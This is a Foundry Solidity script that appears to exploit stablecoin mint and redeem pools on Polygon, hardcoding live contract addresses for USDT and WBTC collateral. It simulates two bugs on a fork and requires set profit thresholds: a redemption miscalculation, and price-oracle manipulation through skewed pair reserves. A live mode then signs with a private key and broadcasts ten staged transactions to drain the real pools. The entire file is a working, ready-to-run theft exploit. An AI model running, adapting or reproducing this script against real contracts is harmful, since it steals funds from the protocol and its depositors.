// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20S { function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); function approve(address,uint256) external returns(bool); }
interface IPoolS {
    function mint(uint256,uint256,uint256) external;
    function redeem(uint256,uint256,uint256) external;
    function collectRedemption() external;
    function getCollateralPrice() external view returns(uint256);
    function redeem_collateral_balances(address) external view returns(uint256);
    function oracle() external view returns(address);
}
interface ITreasS {
    function updateOracles() external;
    function dollarPrice() external view returns(uint256);
    function effective_collateral_ratio() external view returns(uint256);
}
interface IPairS { function getReserves() external view returns(uint112,uint112,uint32); function sync() external; }

contract ExecuteArgano is Script {
    address constant USDT = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
    address constant WBTC = 0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6;
    address constant POOL_U1 = 0xc477EB0071f9BB9cf17b6364d5d2b9EE4540e8F5;
    address constant POOL_U2 = 0x941256B916aDD1e0939C955c5c621768F83E5ed0;
    address constant POOL_B = 0x9341755A2DC178c1278B5cB701e8436187c1A881;
    address constant TREAS_U = 0x9ad9960C788a5345ac37bE638a5593b8e00f8982;
    address constant TREAS_B = 0xABF0480DF2E9876C373CD6d6C963E95447BF750C;
    address constant DOLLAR_U = 0xb98084b918e0F5C769a2BfC1DC820b4515Dd696E;
    address constant DOLLAR_B = 0x8082E780047C0bde420DD730AD3C0D7659a58027;
    address constant PAIR_U = 0x29D2415887cc58b0FFACbD3b08f591DD294883eB;
    address constant PAIR_B = 0x35195cDEf9008BaD0090886C4aFde778D1C6532e;
    address constant AUSDT = 0x6ab707Aca953eDAeFBc4fD23bA73294241490620;
    address constant AWBTC = 0x078f358208685046a11C85e8ad32895DED33A249;
    uint256 constant PIN = 99629000;
    address constant SIM_ATTACKER = address(0xBEEF);

    function run() external {
        uint256 dry = vm.envOr("DRY_RUN", uint256(1));
        if (dry == 1) { _simulate(); return; }
        require(block.chainid == 137, "ABORT: chain id != 137");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        require(pk != 0, "ABORT: PRIVATE_KEY unset");
        uint256 st = vm.envUint("STAGE");
        _stage(st, vm.addr(pk), pk);
    }

    function _forkFund() internal {
        vm.createSelectFork(vm.envString("RPC_URL"), vm.envOr("FORK_BLOCK", PIN));
        address a = SIM_ATTACKER;
        vm.prank(AUSDT); IERC20S(USDT).transfer(a, 1_000_000_000);
        vm.prank(AWBTC); IERC20S(WBTC).transfer(a, 10_000_000);
    }

    function _simulate() internal {
        _forkFund();
        _simBugA(SIM_ATTACKER);
        _forkFund();
        _simBugB_USDT(SIM_ATTACKER);
        _forkFund();
        _simBugB_WBTC(SIM_ATTACKER);
        console2.log("DRY-RUN OK: fork PIN", vm.envOr("FORK_BLOCK", PIN));
    }

    function _simBugA(address a) internal {
        vm.startPrank(a);
        IERC20S(USDT).approve(POOL_U1, type(uint256).max);
        ITreasS(TREAS_U).updateOracles();
        uint256 start = IERC20S(USDT).balanceOf(a);
        IPoolS(POOL_U1).mint(1,0,0);
        uint256 D = ITreasS(TREAS_U).dollarPrice(); uint256 P = IPoolS(POOL_U1).getCollateralPrice();
        uint256 e = ITreasS(TREAS_U).effective_collateral_ratio(); uint256 B = IERC20S(USDT).balanceOf(POOL_U1);
        uint256 d = (B - 1000) * 1e9 * P / (996 * D * e);
        IPoolS(POOL_U1).redeem(d,0,0);
        vm.roll(block.number + 2);
        IPoolS(POOL_U1).collectRedemption();
        vm.stopPrank();
        uint256 p = IERC20S(USDT).balanceOf(a) - start; console2.log("BugA USDT profit raw", p); require(p >= 343_000, "BugA profit below expectation");
    }

    function _simBugB_USDT(address a) internal {
        vm.startPrank(a);
        uint256 simStart = IERC20S(USDT).balanceOf(a);
        console2.log("USDT start", simStart);
        IERC20S(USDT).approve(POOL_U2, type(uint256).max);
        ITreasS(TREAS_U).updateOracles();
        uint256 D0 = ITreasS(TREAS_U).dollarPrice(); uint256 P0 = IPoolS(POOL_U2).getCollateralPrice();
        (uint112 r0, uint112 r1,) = IPairS(PAIR_U).getReserves();
        uint256 targetR0 = 1e12; uint256 dSeed = targetR0 - uint256(r0);
        uint256 cSeed = (dSeed * D0 + (P0 * 997 * 1e9) - 1) / (P0 * 997 * 1e9);
        console2.log("USDT cSeed", cSeed);
        IPoolS(POOL_U2).mint(cSeed,0,0);
        console2.log("AGOUSD after seed", IERC20S(DOLLAR_U).balanceOf(a));
        IERC20S(DOLLAR_U).transfer(PAIR_U, IERC20S(DOLLAR_U).balanceOf(a));
        IPairS(PAIR_U).sync();
        vm.warp(block.timestamp + 601); vm.roll(block.number + 300);
        ITreasS(TREAS_U).updateOracles();
        uint256 Dlow = ITreasS(TREAS_U).dollarPrice();
        console2.log("USDT Dlow", Dlow);
        uint256 rHigh = 1000; uint256 DhighGuess = P0 * rHigh;
        uint256 B = IERC20S(USDT).balanceOf(POOL_U2);
        uint256 e = ITreasS(TREAS_U).effective_collateral_ratio();
        uint256 dNeed = (B - 1000) * 1e21 * P0 / (996 * DhighGuess * e);
        uint256 cMain = (dNeed * 2 * Dlow + (P0 * 997 * 1e9) - 1) / (P0 * 997 * 1e9);
        console2.log("USDT cMain", cMain);
        IPoolS(POOL_U2).mint(cMain,0,0);
        (r0, r1,) = IPairS(PAIR_U).getReserves();
        if (uint256(r1) < rHigh) IERC20S(USDT).transfer(PAIR_U, rHigh - uint256(r1));
        IPairS(PAIR_U).sync();
        vm.warp(block.timestamp + 601); vm.roll(block.number + 300);
        ITreasS(TREAS_U).updateOracles();
        uint256 Dhigh = ITreasS(TREAS_U).dollarPrice();
        console2.log("USDT Dhigh", Dhigh);
        uint256 B2 = IERC20S(USDT).balanceOf(POOL_U2);
        uint256 dRedeem = (B2 - 1000) * 1e21 * P0 / (996 * Dhigh * e);
        uint256 dBal = IERC20S(DOLLAR_U).balanceOf(a);
        if (dRedeem > dBal) dRedeem = dBal;
        IPoolS(POOL_U2).redeem(dRedeem,0,0);
        vm.roll(block.number + 10);
        IPoolS(POOL_U2).collectRedemption();
        uint256 end = IERC20S(USDT).balanceOf(a);
        vm.stopPrank();
        uint256 p = end - simStart; console2.log("BugB USDT profit raw", p); require(p >= 332_000, "BugB USDT profit below expectation");
    }

    function _simBugB_WBTC(address a) internal {
        vm.startPrank(a);
        IERC20S(WBTC).approve(POOL_B, type(uint256).max);
        ITreasS(TREAS_B).updateOracles();
        uint256 D0 = ITreasS(TREAS_B).dollarPrice(); uint256 P0 = IPoolS(POOL_B).getCollateralPrice();
        (uint112 r0, uint112 r1,) = IPairS(PAIR_B).getReserves();
        uint256 targetR1 = uint256(r0) * 1e10; uint256 dSeed = targetR1 - uint256(r1);
        uint256 cSeed = (dSeed * D0 + (P0 * 997 * 1e7) - 1) / (P0 * 997 * 1e7);
        IPoolS(POOL_B).mint(cSeed,0,0);
        IERC20S(DOLLAR_B).transfer(PAIR_B, IERC20S(DOLLAR_B).balanceOf(a));
        IPairS(PAIR_B).sync();
        vm.warp(block.timestamp + 601); vm.roll(block.number + 300);
        ITreasS(TREAS_B).updateOracles();
        uint256 Dlow = ITreasS(TREAS_B).dollarPrice();
        uint256 rHigh = 10; uint256 DhighGuess = P0 * rHigh;
        uint256 B = IERC20S(WBTC).balanceOf(POOL_B);
        uint256 e = ITreasS(TREAS_B).effective_collateral_ratio();
        uint256 dNeed = (B - 1) * 1e19 * P0 / (996 * DhighGuess * e);
        uint256 cMain = (dNeed * 2 * Dlow + (P0 * 997 * 1e7) - 1) / (P0 * 997 * 1e7);
        IPoolS(POOL_B).mint(cMain,0,0);
        (r0, r1,) = IPairS(PAIR_B).getReserves();
        if (uint256(r0) < rHigh) IERC20S(WBTC).transfer(PAIR_B, rHigh - uint256(r0));
        IPairS(PAIR_B).sync();
        vm.warp(block.timestamp + 601); vm.roll(block.number + 300);
        ITreasS(TREAS_B).updateOracles();
        uint256 Dhigh = ITreasS(TREAS_B).dollarPrice();
        uint256 B2 = IERC20S(WBTC).balanceOf(POOL_B);
        uint256 dRedeem = (B2 - 1) * 1e19 * P0 / (996 * Dhigh * e);
        uint256 dBal = IERC20S(DOLLAR_B).balanceOf(a);
        if (dRedeem > dBal) dRedeem = dBal;
        IPoolS(POOL_B).redeem(dRedeem,0,0);
        vm.roll(block.number + 10);
        IPoolS(POOL_B).collectRedemption();
        uint256 end = IERC20S(WBTC).balanceOf(a);
        vm.stopPrank();
        uint256 p = end - 10_000_000; console2.log("BugB WBTC profit sats", p); require(p >= 1_000, "BugB WBTC profit below expectation");
    }

    // Live broadcast stages. Stage numbers:
    // 1 BugA approve+update+mint+redeem | 2 BugA collect
    // 3 BugB-USDT seed/oracle-low prep | 4 BugB-USDT main mint+pair raise
    // 5 BugB-USDT redeem | 6 BugB-USDT collect
    // 7 BugB-WBTC seed prep | 8 BugB-WBTC main mint+pair raise
    // 9 BugB-WBTC redeem | 10 BugB-WBTC collect
    function _stage(uint256 st, address attacker, uint256 pk) internal {
        require(st >= 1 && st <= 10, "ABORT: STAGE 1..10");
        vm.startBroadcast(pk);
        if (st == 1) {
            IERC20S(USDT).approve(POOL_U1, type(uint256).max);
            ITreasS(TREAS_U).updateOracles();
            IPoolS(POOL_U1).mint(1,0,0);
            _redeemU1(attacker);
        } else if (st == 2) {
            IPoolS(POOL_U1).collectRedemption();
        } else if (st == 3) {
            IERC20S(USDT).approve(POOL_U2, type(uint256).max);
            ITreasS(TREAS_U).updateOracles();
            uint256 D0 = ITreasS(TREAS_U).dollarPrice(); uint256 P0 = IPoolS(POOL_U2).getCollateralPrice();
            (uint112 r0, uint112 r1,) = IPairS(PAIR_U).getReserves(); r1;
            uint256 dSeed = 1e12 - uint256(r0);
            uint256 cSeed = (dSeed * D0 + (P0 * 997 * 1e9) - 1) / (P0 * 997 * 1e9);
            IPoolS(POOL_U2).mint(cSeed,0,0);
            IERC20S(DOLLAR_U).transfer(PAIR_U, IERC20S(DOLLAR_U).balanceOf(attacker));
            IPairS(PAIR_U).sync();
        } else if (st == 4) {
            ITreasS(TREAS_U).updateOracles();
            uint256 Dlow = ITreasS(TREAS_U).dollarPrice(); uint256 P0 = IPoolS(POOL_U2).getCollateralPrice();
            uint256 B = IERC20S(USDT).balanceOf(POOL_U2); uint256 e = ITreasS(TREAS_U).effective_collateral_ratio();
            uint256 dNeed = (B - 1000) * 1e21 * P0 / (996 * (P0 * 1000) * e);
            uint256 cMain = (dNeed * 2 * Dlow + (P0 * 997 * 1e9) - 1) / (P0 * 997 * 1e9);
            IPoolS(POOL_U2).mint(cMain,0,0);
            (, uint112 r1,) = IPairS(PAIR_U).getReserves();
            if (uint256(r1) < 1000) IERC20S(USDT).transfer(PAIR_U, 1000 - uint256(r1));
            IPairS(PAIR_U).sync();
        } else if (st == 5) {
            ITreasS(TREAS_U).updateOracles();
            uint256 Dhigh = ITreasS(TREAS_U).dollarPrice(); uint256 P0 = IPoolS(POOL_U2).getCollateralPrice();
            uint256 B2 = IERC20S(USDT).balanceOf(POOL_U2); uint256 e = ITreasS(TREAS_U).effective_collateral_ratio();
            uint256 dRedeem = (B2 - 1000) * 1e21 * P0 / (996 * Dhigh * e);
            uint256 dBal = IERC20S(DOLLAR_U).balanceOf(attacker);
            if (dRedeem > dBal) dRedeem = dBal;
            IPoolS(POOL_U2).redeem(dRedeem,0,0);
        } else if (st == 6) {
            IPoolS(POOL_U2).collectRedemption();
        } else if (st == 7) {
            IERC20S(WBTC).approve(POOL_B, type(uint256).max);
            ITreasS(TREAS_B).updateOracles();
            uint256 D0 = ITreasS(TREAS_B).dollarPrice(); uint256 P0 = IPoolS(POOL_B).getCollateralPrice();
            (uint112 r0, uint112 r1,) = IPairS(PAIR_B).getReserves(); r1;
            uint256 dSeed = uint256(r0) * 1e10 - uint256(r1);
            uint256 cSeed = (dSeed * D0 + (P0 * 997 * 1e7) - 1) / (P0 * 997 * 1e7);
            IPoolS(POOL_B).mint(cSeed,0,0);
            IERC20S(DOLLAR_B).transfer(PAIR_B, IERC20S(DOLLAR_B).balanceOf(attacker));
            IPairS(PAIR_B).sync();
        } else if (st == 8) {
            ITreasS(TREAS_B).updateOracles();
            uint256 Dlow = ITreasS(TREAS_B).dollarPrice(); uint256 P0 = IPoolS(POOL_B).getCollateralPrice();
            uint256 B = IERC20S(WBTC).balanceOf(POOL_B); uint256 e = ITreasS(TREAS_B).effective_collateral_ratio();
            uint256 dNeed = (B - 1) * 1e19 * P0 / (996 * (P0 * 10) * e);
            uint256 cMain = (dNeed * 2 * Dlow + (P0 * 997 * 1e7) - 1) / (P0 * 997 * 1e7);
            IPoolS(POOL_B).mint(cMain,0,0);
            (uint112 r0,,) = IPairS(PAIR_B).getReserves();
            if (uint256(r0) < 10) IERC20S(WBTC).transfer(PAIR_B, 10 - uint256(r0));
            IPairS(PAIR_B).sync();
        } else if (st == 9) {
            ITreasS(TREAS_B).updateOracles();
            uint256 Dhigh = ITreasS(TREAS_B).dollarPrice(); uint256 P0 = IPoolS(POOL_B).getCollateralPrice();
            uint256 B2 = IERC20S(WBTC).balanceOf(POOL_B); uint256 e = ITreasS(TREAS_B).effective_collateral_ratio();
            uint256 dRedeem = (B2 - 1) * 1e19 * P0 / (996 * Dhigh * e);
            uint256 dBal = IERC20S(DOLLAR_B).balanceOf(attacker);
            if (dRedeem > dBal) dRedeem = dBal;
            IPoolS(POOL_B).redeem(dRedeem,0,0);
        } else if (st == 10) {
            IPoolS(POOL_B).collectRedemption();
        }
        vm.stopBroadcast();
    }

    function _redeemU1(address attacker) internal {
        uint256 D = ITreasS(TREAS_U).dollarPrice(); uint256 P = IPoolS(POOL_U1).getCollateralPrice();
        uint256 e = ITreasS(TREAS_U).effective_collateral_ratio(); uint256 B = IERC20S(USDT).balanceOf(POOL_U1);
        uint256 d = (B - 1000) * 1e9 * P / (996 * D * e);
        require(d <= IERC20S(DOLLAR_U).balanceOf(attacker), "ABORT: dRedeem > AGOUSD");
        IPoolS(POOL_U1).redeem(d,0,0);
    }
}
